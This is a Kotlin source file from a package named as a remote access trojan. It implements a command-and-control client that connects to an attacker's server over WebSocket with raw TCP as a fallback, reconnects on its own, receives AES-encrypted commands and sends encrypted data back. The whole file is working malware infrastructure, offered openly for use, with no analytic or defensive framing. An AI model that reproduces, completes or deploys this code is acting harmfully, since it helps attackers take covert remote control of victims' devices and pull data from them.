ackage com.cyberneurova.rat.core

import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.Request
import okhttp3.Response
import okhttp3.WebSocket
import okhttp3.WebSocketListener
import org.json.JSONObject
import java.io.IOException
import java.net.InetSocketAddress
import java.net.Socket
import java.nio.charset.StandardCharsets
import java.util.concurrent.TimeUnit

/**
 * Dual-Protocol C2 Communication Engine.
 * Supports TCP for low-latency commands and WebSocket for persistent bidirectional communication.
 */
class C2Client(private val scope: CoroutineScope) {

    private var tcpSocket: Socket? = null
    private var ws: WebSocket? = null
    private var isConnected = false
    private var isRunning = true
    private var monitorJob: Job? = null

    interface CommandListener {
        fun onCommandReceived(command: JSONObject)
        fun onConnectionStatusChanged(status: Boolean)
    }

    private var listener: CommandListener? = null

    fun setListener(listener: CommandListener) {
        this.listener = listener
    }

    fun connect() {
        if (isConnected || !isRunning) return
        scope.launch(Dispatchers.IO) {
            while (isRunning && !isConnected) {
                // Try WebSocket first (better for proxies)
                if (!connectWebSocket()) {
                    // Fallback to Raw TCP
                    if (!connectTcp()) {
                        delay(5000)
                        continue
                    }
                }
                isConnected = true
                listener?.onConnectionStatusChanged(true)
                startMonitoring()
                break
            }
        }
    }

    private suspend fun connectWebSocket(): Boolean {
        val host = ConfigManager.getC2Host()
        val port = ConfigManager.getWsPort()
        val url = "ws://$host:$port/ws"
        
        val client = OkHttpClient.Builder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(0, TimeUnit.MILLISECONDS)
            .build()

        val request = Request.Builder().url(url).build()

        return withContext(Dispatchers.IO) {
            try {
                ws = client.newWebSocket(request, object : WebSocketListener() {
                    override fun onMessage(webSocket: WebSocket, text: String) {
                        handleIncomingData(text)
                    }
                    override fun onFailure(webSocket: WebSocket, t: Throwable, response: Response?) {
                        scope.launch { 
                            isConnected = false
                            listener?.onConnectionStatusChanged(false)
                        }
                    }
                })
                delay(1000)
                ws != null
            } catch (e: Exception) {
                false
            }
        }
    }

    private suspend fun connectTcp(): Boolean {
        val host = ConfigManager.getC2Host()
        val port = ConfigManager.getTcpPort()
        
        return withContext(Dispatchers.IO) {
            try {
                tcpSocket = Socket()
                tcpSocket!!.connect(InetSocketAddress(host, port), 5000)
                tcpSocket!!.soTimeout = 0
                true
            } catch (e: IOException) {
                false
            }
        }
    }

    private fun startMonitoring() {
        monitorJob?.cancel()
        monitorJob = scope.launch(Dispatchers.IO) {
            while (isRunning && isConnected) {
                // Only need to actively read for TCP sockets.
                // WebSocket messages are handled by the listener callback above.
                if (tcpSocket != null && tcpSocket!!.isConnected) {
                    try {
                        val input = tcpSocket!!.getInputStream()
                        val buffer = ByteArray(4096)
                        val bytesRead = input.read(buffer)
                        if (bytesRead > 0) {
                            val data = String(buffer, 0, bytesRead, StandardCharsets.UTF_8)
                            handleIncomingData(data)
                        } else if (bytesRead == -1) {
                            break
                        }
                    } catch (e: Exception) {
                        break
                    }
                } else {
                    delay(1000)
                }
            }
            
            if (isRunning) {
                isConnected = false
                listener?.onConnectionStatusChanged(false)
                delay(3000)
                connect()
            }
        }
    }

    private fun handleIncomingData(rawData: String) {
        try {
            val decrypted = CryptoManager.decrypt(rawData, ConfigManager.getAesKey())
            if (decrypted.isNotEmpty()) {
                val json = JSONObject(decrypted)
                listener?.onCommandReceived(json)
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    fun sendData(payload: JSONObject) {
        if (!isConnected) return
        val encrypted = CryptoManager.encrypt(payload.toString(), ConfigManager.getAesKey())
        
        scope.launch(Dispatchers.IO) {
            try {
                if (ws != null) {
                    ws!!.send(encrypted)
                } else if (tcpSocket != null) {
                    tcpSocket!!.getOutputStream().write(encrypted.toByteArray(StandardCharsets.UTF_8))
                    tcpSocket!!.getOutputStream().flush()
                }
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
    }

    fun disconnect() {
        isRunning = false
        monitorJob?.cancel()
        ws?.close(1000, "Close")
        tcpSocket?.close()
        isConnected = false
    }
}
